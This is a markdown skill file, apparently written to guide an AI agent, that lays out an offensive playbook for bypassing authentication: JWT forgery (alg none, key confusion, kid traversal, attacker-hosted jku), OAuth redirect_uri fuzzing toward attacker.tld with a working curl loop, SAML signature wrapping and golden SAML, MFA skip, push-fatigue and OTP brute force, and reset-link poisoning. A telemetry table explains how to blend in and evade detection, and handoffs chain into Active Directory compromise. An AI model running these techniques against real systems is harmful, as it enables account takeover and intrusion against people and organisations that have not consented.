---
name: s3x-auth-token-bypass
description: Break authentication and sessions — JWT (alg none, key confusion, jku/kid, weak HMAC), OAuth/OIDC redirect and PKCE abuse, SAML XSW and signature stripping, MFA skip and fatigue, fixation, remember-me and reset-token flaws, SSO/ADFS paths into AD. Use when the target has a login, SSO or token system. Skip anonymous apps.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [jwt, oauth, oidc, saml, mfa, session, sso, auth-bypass]
---

# 🔑 Authentication & Token Bypass

> Identity is string comparison somewhere. Find that `if` and the castle is a
> doorman with a clipboard.

## When to use

- Any login, SSO, OAuth, SAML, magic-link, reset, invite, or token endpoint.
- Recon found `/adfs`, `/saml`, `/.well-known/openid-configuration`, Okta/Auth0.

## Preconditions

- At least one test account, enrolled through the full MFA flow if MFA exists.
- IdP configuration mapped (`/.well-known/openid-configuration`, `jwks_uri`).
- A second browser profile to hold a pre-MFA state while testing skip paths.
- A way to decode/edit JWTs (jwt_tool, manual base64url).

## Phase 0 — Map the auth architecture

```
/.well-known/openid-configuration   -> issuer, jwks_uri, grant types, response modes
/.well-known/jwks.json | /oauth/jwks -> key set, kids
Auth0/Okta/Entra tenant  -> issuer, claims, MFA policy shape
SAML metadata (/saml/metadata, /FederationMetadata/2007-06/...) -> IdP, bindings
```

Capture a token for each role and decode everything. Record the whole session
lifecycle: issue, refresh, revoke, logout, parallel sessions.

## JWT

### Decode and classify

```bash
cut -d. -f1,2 token | tr '.' '\n' | while read -r s; do
  python3 -c "import sys,base64,json;s=sys.argv[1];print(json.dumps(json.loads(base64.urlsafe_b64decode(s+'='*(-len(s)%4))),indent=1))" "$s"
done
```

Only `{"alg":"HS256"}` + a *symmetric* signature is brute-forcible. RS256 needs
a key leak or a parser bug. Note `kid`, `jku`, `x5u`, `typ`, `cty`.

### Attack ladder

1. **`alg: none`** — re-encode header with `"alg":"none"`, empty signature. Also
   try casing variants `None`, `NONE`, signing with the empty string.
2. **HS256 with the public key as secret** — if the server accepts HS256 while
   configured for RS256, sign with the PEM body as the HMAC key.
3. **Weak HMAC secret** —

```bash
python3 jwt_tool.py -M at -t "https://$T/api/me" -rh "Authorization: Bearer $TOK" \
  -d /usr/share/wordlists/rockyou.txt
hashcat -m 16500 token.jwt rockyou.txt        # offline, if you only have the token
```

4. **`kid` injection** — path traversal to a known file served as key
   (`kid: ../../../../dev/null` → empty key; `kid: /proc/self/environ`),
   SQLi in `kid` when it looks up a DB row.
5. **`jku`/`x5u`** — point at your own JWKS URL (with `Host` allowlist bypass if
   one exists), serve a key you own, sign RS256 freely.
6. **Claim abuse** — `sub`, `role`, `scope`, `tenant`, `email_verified`,
   `aud` array confusion (`aud: ["x","admin"]`), numeric-vs-string `sub`
   confusion, `exp` far-future, `iat` in the past for cache effects.
7. **Signature stripping via parser confusion** — duplicate keys in the JSON
   header (last wins for one parser), raw/base64 payload swap, `"alg":"HS256"}`
   trailing garbage.

### Verification that matters

A token that decodes is not a token that *works*. Replay against a
privileged endpoint and diff the response from your original role.

## OAuth 2.0 / OIDC

| Flaw | Test |
|------|------|
| Loose `redirect_uri` | `//attacker.tld`, `https://target.tld.attacker.tld`, `@` tricks, path traversal (`/cb/..%2f..%2f@evil`), extra `?`/`#`, case and port variants |
| Subdomain wildcard | Any user-content subdomain you can host on |
| Missing PKCE | Capture code with a public client, redeem from your own host |
| `response_mode=fragment` | Token in `location.hash` → leaks via `window.opener`/referer |
| Implicit flow live | `response_type=token` accepted |
| `state` absent/mirrored | CSRF into account linking |
| **Mix-up** | Multiple IdPs, cross-issuer code redemption |
| `prompt=none` | Silent auth as the victim after consent |
| Scope escalation | `scope=openid profile email admin offline_access` |
| Token passthrough | Access token accepted by a *different* audience's API |

```bash
# redirect_uri fuzz — look for a 302 with `code=` in Location
for u in "//attacker.tld" "https://$T.attacker.tld" "https://$T%2f@attacker.tld" \
         "https://$T/cb/../@attacker.tld" "https://$T/cb?x=@attacker.tld"; do
  curl -s -o /dev/null -w "$u -> %{redirect_url}\n" \
    "https://idp/authorize?client_id=$CID&redirect_uri=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$u")&response_type=code&scope=openid"
done
```

Also: check `/userinfo`, `/introspect`, `/revoke` for auth, and whether refresh
tokens survive password change (they usually do — report it).

## SAML

- **XML Signature Wrapping (XSW)**: add a second, unsigned assertion with your
  admin by moving the signed one into a nested location (8 documented variants).
  Tooling: `SAMLRaider`, `burp-saml-editor`.
- **Signature stripping**: remove `<ds:Signature>` if the SP does not require it.
- **Comment/namespace confusion** in `NameID`, `AttributeValue`.
- **Recipient/Audience** not validated → replay against another SP.
- **Deflate/base64 transport** — decode `SAMLResponse`, edit, re-deflate
  (`python3 -c "import zlib,base64,sys;print(base64.b64encode(zlib.compress(open('x.xml','rb').read())[2:-4]))"`).
- **XXE** inside the assertion when the parser is naive (chain
  `s3x-injection-mastery`).
- **ADFS + AD**: a compromised signing cert → golden SAML for any user, any SP
  (chain `s3x-ad-persistence-tier0`).

## MFA

- **Response manip**: missing `code` param, `code=""`, `code=null`,
  `code[]=`, re-send the *previous* valid code, replay a code across attempts
  (no per-attempt nonce), code reuse inside the window.
- **Flow skip**: hit `/post-login` or the app root directly with a
  pre-MFA cookie; call a protected API with the pre-MFA token.
- **Enrollment hijack**: add your own TOTP device while the session is valid.
- **Backup codes**: often not rate-limited, sometimes deterministic.
- **Fatigue/`push`**: spam pushes (`X` requests) — user approves.
- **OTP brute force** with alias/batch: 000000-999999 in one GraphQL request or
  via HTTP/2 single-packet. Watch for a per-IP-only counter.
- **WebAuthn**: check `userVerification` requirement, origin validation, and
  whether a *removed* key still authenticates.

## Sessions, reset, remember-me

| Target | Test |
|--------|------|
| Session fixation | Set `Cookie: SID=known`, login, is the SID unchanged? |
| Cookie flags | `HttpOnly`, `Secure`, `SameSite`, `__Host-` prefix, `Path` scope |
| Logout | Is the server-side session really invalidated? Replay the old cookie |
| Parallel sessions | 20 logins — all valid? Token-bound to IP/UA? |
| Reset token | Length/entropy, expiry, single-use, invalidated on password change, leaked in referer, host-header poisoning in the link |
| Host header poisoning | `X-Forwarded-Host: attacker` on `/forgot` → link in the email points at you |
| Remember-me | Predictable `user:hash` shape, `hash = md5(password)` → crack offline |
| Invite links | Reusable, not bound to email, admin-role default |
| JWT in localStorage | XSS chain (see `s3x-client-side-exploitation`) |

## Post-auth: tokens to domain

Check: does the SSO token also authenticate ADFS/Exchange/VPN? Does the app
return a Kerberos ticket, a `PRT`, or a device cert on `/device`? Any of those is
a handoff into `s3x-active-directory-assault`.

## Telemetry map

| Action | Artifact | Blending |
|--------|----------|----------|
| Token replay | auth log, same session, odd UA | match the original UA |
| OTP brute force | thousands of code failures | batch in 1-2 requests |
| redirect_uri fuzz | 302s at the IdP | one per candidate, 2 s apart |
| Forgotten-password spam | mail send quota | 3-5 max |
| Push fatigue | per-user device log | 5-10 pushes, spaced |

## Failure modes

- **`invalid_client` on every redirect test** — client requires exact match and
  PKCE; test the *registered* URI with a path/query append instead.
- **Token decodes but 401** — you broke a claim or signature; verify with the
  real key before changing logic.
- **No MFA on the test account** — enroll the test account first, then test skip
  paths from a second browser.
- **SAML responds 500** — usually base64/encoding damage; re-deflate correctly.

## Checklist

- [ ] Auth architecture and every endpoint mapped
- [ ] Token claims decoded for all roles
- [ ] JWT ladder exhausted, replay verified
- [ ] redirect_uri matrix run incl. parser-confusion variants
- [ ] MFA skip paths tested from a pre-MFA state
- [ ] Reset/invite/remember-me logic fully inverted
- [ ] Escalation to AD/SSO assets checked
- [ ] Each bypass proven with before/after role diff

## Handoff

→ `s3x-active-directory-assault` (ticket/PRT/device cert), `s3x-api-graphql-abuse`
(the token's real scope), `s3x-ad-persistence-tier0` (SAML signing key),
`s3x-report-deliverable`.
